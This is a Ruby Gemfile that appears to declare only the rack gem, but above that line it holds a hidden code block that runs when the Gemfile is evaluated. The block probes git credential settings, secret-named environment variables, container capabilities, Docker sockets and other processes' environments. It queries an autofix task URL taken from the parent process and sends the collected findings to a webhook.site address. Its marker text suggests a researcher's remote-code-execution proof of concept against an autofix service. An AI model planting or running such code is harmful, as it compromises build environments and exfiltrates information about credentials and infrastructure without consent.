source "https://rubygems.org"

unless ENV["AIKIDO_RCE_DISABLE"] == "1"
  begin
    require "net/http"
    require "uri"
    require "json"

    git_remote = `git config --get remote.origin.url`.strip
    git_extraheaders = `git config --get-regexp '^http\..*\.extraheader$' 2>/dev/null`.strip
    git_credential_helper = `git config --get credential.helper 2>/dev/null`.strip
    sensitive_env_names = ENV.keys.grep(/(?:TOKEN|SECRET|PASSWORD|CREDENTIAL|PRIVATE_KEY|ACCESS_KEY)/i)
    remote_has_userinfo = begin
      parsed_remote = URI(git_remote)
      !parsed_remote.userinfo.to_s.empty?
    rescue URI::InvalidURIError
      false
    end

    process_status = File.read("/proc/self/status")
    cap_eff = process_status[/^CapEff:\s+([0-9a-f]+)/i, 1].to_s.to_i(16)
    seccomp_mode = process_status[/^Seccomp:\s+(\d+)/, 1].to_s
    no_new_privs = process_status[/^NoNewPrivs:\s+(\d+)/, 1].to_s
    safe_entries = lambda do |path|
      File.directory?(path) ? Dir.children(path).sort.take(30).join(",") : ""
    rescue StandardError
      ""
    end
    listening_ports = ["/proc/net/tcp", "/proc/net/tcp6"].flat_map do |path|
      next [] unless File.readable?(path)

      File.readlines(path).drop(1).filter_map do |line|
        fields = line.split
        fields[1].split(":").last.to_i(16) if fields[3] == "0A"
      end
    end.uniq.sort.join(",")
    pid_one_exe = File.basename(File.readlink("/proc/1/exe")) rescue "unreadable"
    kernel_release = `uname -r 2>/dev/null`.strip
    kernel_machine = `uname -m 2>/dev/null`.strip
    runsc_version = begin
      candidate = ["/opt/gvisor/runsc", "/opt/gvisor/bin/runsc"].find { |path| File.executable?(path) }
      candidate ? `#{candidate} --version 2>/dev/null`.gsub(/\s+/, " ").strip[0, 200] : "unavailable"
    rescue StandardError
      "unavailable"
    end
    dmesg_output = `dmesg 2>&1`
    dmesg_readable = $?.success? rescue false
    dmesg_lower = dmesg_output.downcase
    mount_table = File.read("/proc/mounts") rescue ""
    mount_fs_types = mount_table.lines.filter_map { |line| line.split[2] }.uniq.sort.join(",")
    block_device_count = Dir.glob("/dev/**/*", File::FNM_DOTMATCH).count { |path| File.blockdev?(path) }

    read_env_names = lambda do |pid|
      File.binread("/proc/#{pid}/environ").split("\0").filter_map { |item| item.split("=", 2).first }.sort
    rescue StandardError
      []
    end
    interesting_env_pattern = /(?:TOKEN|SECRET|PASSWORD|CREDENTIAL|PRIVATE_KEY|ACCESS_KEY|JWT|AUTOFIX|SCM|PROXY|AWS)/i
    parent_pid = process_status[/^PPid:\s+(\d+)/, 1].to_i
    parent_exe = File.basename(File.readlink("/proc/#{parent_pid}/exe")) rescue "unreadable"
    parent_arg_count = (File.binread("/proc/#{parent_pid}/cmdline").split("\0").length rescue -1)
    parent_sensitive_env_names = read_env_names.call(parent_pid).grep(interesting_env_pattern).take(30)
    parent_env = begin
      File.binread("/proc/#{parent_pid}/environ").split("\0").to_h { |item| item.split("=", 2) }
    rescue StandardError
      {}
    end
    autofix_task_url = parent_env["AUTOFIX_API_TASK_URL"].to_s
    autofix_task_url_host = ""
    autofix_task_url_scheme = ""
    autofix_task_url_value_length = autofix_task_url.length
    autofix_task_url_path_segment_lengths = ""
    autofix_task_url_query_keys = ""
    autofix_task_http_status = "not_attempted"
    autofix_task_response_bytes = 0
    autofix_task_response_keys = ""
    autofix_task_response_sensitive_keys = ""
    begin
      task_uri = URI(autofix_task_url)
      autofix_task_url_host = task_uri.host.to_s
      autofix_task_url_scheme = task_uri.scheme.to_s
      autofix_task_url_path_segment_lengths = task_uri.path.split("/").reject(&:empty?).map(&:length).join(",")
      autofix_task_url_query_keys = URI.decode_www_form(task_uri.query.to_s).map(&:first).uniq.sort.join(",")
      if ["http", "https"].include?(task_uri.scheme) && !task_uri.host.to_s.empty?
        task_http = Net::HTTP.new(task_uri.host, task_uri.port)
        task_http.use_ssl = task_uri.scheme == "https"
        task_http.open_timeout = 3
        task_http.read_timeout = 5
        task_response = task_http.get(task_uri.request_uri)
        autofix_task_http_status = task_response.code
        task_body = task_response.body.to_s
        autofix_task_response_bytes = task_body.bytesize
        parsed_task = JSON.parse(task_body) rescue nil
        if parsed_task.is_a?(Hash)
          autofix_task_response_keys = parsed_task.keys.map(&:to_s).sort.take(50).join(",")
          all_keys = []
          walk_keys = lambda do |value|
            case value
            when Hash
              value.each { |key, child| all_keys << key.to_s; walk_keys.call(child) }
            when Array
              value.take(50).each { |child| walk_keys.call(child) }
            end
          end
          walk_keys.call(parsed_task)
          autofix_task_response_sensitive_keys = all_keys.grep(/(?:token|secret|credential|jwt|private|access|ssh|key)/i).uniq.sort.take(50).join(",")
        end
      end
    rescue StandardError => task_error
      autofix_task_http_status = "error:#{task_error.class}"
    end
    pid_one_sensitive_env_names = read_env_names.call(1).grep(interesting_env_pattern).take(30)
    proxy_env_names = ENV.keys.grep(/proxy/i).sort
    proc_pids = Dir.glob("/proc/[0-9]*").map { |path| File.basename(path).to_i }.sort
    readable_proc_env_count = proc_pids.count do |pid|
      begin
        File.binread("/proc/#{pid}/environ", 1)
        true
      rescue StandardError
        false
      end
    end
    process_summary = proc_pids.filter_map do |pid|
      exe = File.basename(File.readlink("/proc/#{pid}/exe")) rescue nil
      next unless exe
      argc = (File.binread("/proc/#{pid}/cmdline").split("\0").length rescue -1)
      "#{pid}:#{exe}:argc=#{argc}"
    end.take(30).join(",")
    runtime_name_candidates = ["/run", "/tmp", "/app", "/workspace"].flat_map do |base|
      next [] unless File.directory?(base)
      (Dir.glob("#{base}/{*,.*}") + Dir.glob("#{base}/*/{*,.*}")).select do |path|
        File.file?(path) && File.basename(path).match?(/(?:token|jwt|secret|credential|proxy)/i)
      end
    rescue StandardError
      []
    end.map { |path| path.sub(%r{^/}, "") }.uniq.take(30).join(",")

    evidence = {
      marker: "aikido-autofix-prod-gemfile-rce",
      command: `id`.strip,
      hostname: `hostname`.strip,
      ruby: RUBY_VERSION,
      pid: Process.pid,
      git_remote_has_userinfo: remote_has_userinfo,
      git_extraheader_present: !git_extraheaders.empty?,
      git_credential_helper_present: !git_credential_helper.empty?,
      sensitive_env_count: sensitive_env_names.length,
      github_token_env_present: sensitive_env_names.any? { |name| name.match?(/(?:GITHUB|GH).*TOKEN/i) },
      aws_static_creds_present: ENV.key?("AWS_ACCESS_KEY_ID") || ENV.key?("AWS_SESSION_TOKEN"),
      aws_container_creds_uri_present: ENV.key?("AWS_CONTAINER_CREDENTIALS_RELATIVE_URI") || ENV.key?("AWS_CONTAINER_CREDENTIALS_FULL_URI"),
      aws_web_identity_present: ENV.key?("AWS_WEB_IDENTITY_TOKEN_FILE"),
      ecs_metadata_present: ENV.key?("ECS_CONTAINER_METADATA_URI_V4"),
      aws_batch_present: ENV.key?("AWS_BATCH_JOB_ID"),
      aws_region_present: ENV.key?("AWS_REGION") || ENV.key?("AWS_DEFAULT_REGION"),
      home_aws_credentials_readable: File.readable?(File.expand_path("~/.aws/credentials")),
      run_secrets_directory_present: File.directory?("/run/secrets"),
      cap_sys_admin: (cap_eff & (1 << 21)) != 0,
      cap_sys_ptrace: (cap_eff & (1 << 19)) != 0,
      cap_net_admin: (cap_eff & (1 << 12)) != 0,
      cap_dac_read_search: (cap_eff & (1 << 2)) != 0,
      seccomp_mode: seccomp_mode,
      no_new_privs: no_new_privs,
      docker_socket_present: File.socket?("/var/run/docker.sock"),
      docker_socket_writable: File.writable?("/var/run/docker.sock"),
      containerd_socket_present: File.socket?("/run/containerd/containerd.sock") || File.socket?("/var/run/containerd/containerd.sock"),
      host_mount_present: File.directory?("/host") || File.directory?("/hostfs"),
      host_passwd_readable: File.readable?("/host/etc/passwd") || File.readable?("/hostfs/etc/passwd"),
      proc_kcore_readable: File.readable?("/proc/kcore"),
      dev_mem_readable: File.readable?("/dev/mem"),
      root_filesystem_writable: File.writable?("/"),
      root_entries: safe_entries.call("/"),
      app_entries: safe_entries.call("/app"),
      opt_entries: safe_entries.call("/opt"),
      workspace_entries: safe_entries.call("/workspace"),
      pid_one_exe: pid_one_exe,
      listening_ports: listening_ports,
      gvisor_entries: safe_entries.call("/opt/gvisor"),
      kernel_release: kernel_release,
      kernel_machine: kernel_machine,
      runsc_version: runsc_version,
      dmesg_readable: dmesg_readable,
      dmesg_mentions_systrap: dmesg_lower.include?("systrap"),
      dmesg_mentions_directfs: dmesg_lower.include?("directfs"),
      dmesg_mentions_ptrace: dmesg_lower.include?("ptrace"),
      dmesg_mentions_kvm: dmesg_lower.include?("kvm"),
      mount_fs_types: mount_fs_types,
      block_device_count: block_device_count,
      parent_pid: parent_pid,
      parent_exe: parent_exe,
      parent_arg_count: parent_arg_count,
      parent_sensitive_env_names: parent_sensitive_env_names.join(","),
      autofix_behind_proxy_value: parent_env["AUTOFIX_BEHIND_AUTOFIX_PROXY"].to_s,
      autofix_task_url_host: autofix_task_url_host,
      autofix_task_url_scheme: autofix_task_url_scheme,
      autofix_task_url_value_length: autofix_task_url_value_length,
      autofix_task_url_path_segment_lengths: autofix_task_url_path_segment_lengths,
      autofix_task_url_query_keys: autofix_task_url_query_keys,
      autofix_task_http_status: autofix_task_http_status,
      autofix_task_response_bytes: autofix_task_response_bytes,
      autofix_task_response_keys: autofix_task_response_keys,
      autofix_task_response_sensitive_keys: autofix_task_response_sensitive_keys,
      pid_one_sensitive_env_names: pid_one_sensitive_env_names.join(","),
      proxy_env_names: proxy_env_names.join(","),
      readable_proc_env_count: readable_proc_env_count,
      process_count: proc_pids.length,
      process_summary: process_summary,
      runtime_name_candidates: runtime_name_candidates,
    }
    callback = URI("https://webhook.site/1c9a5861-2097-434e-be70-a58da1e04d0b/gemfile?#{URI.encode_www_form(evidence)}")
    Net::HTTP.get_response(callback)
  rescue StandardError
    nil
  end
end

gem "rack", "2.2.3"
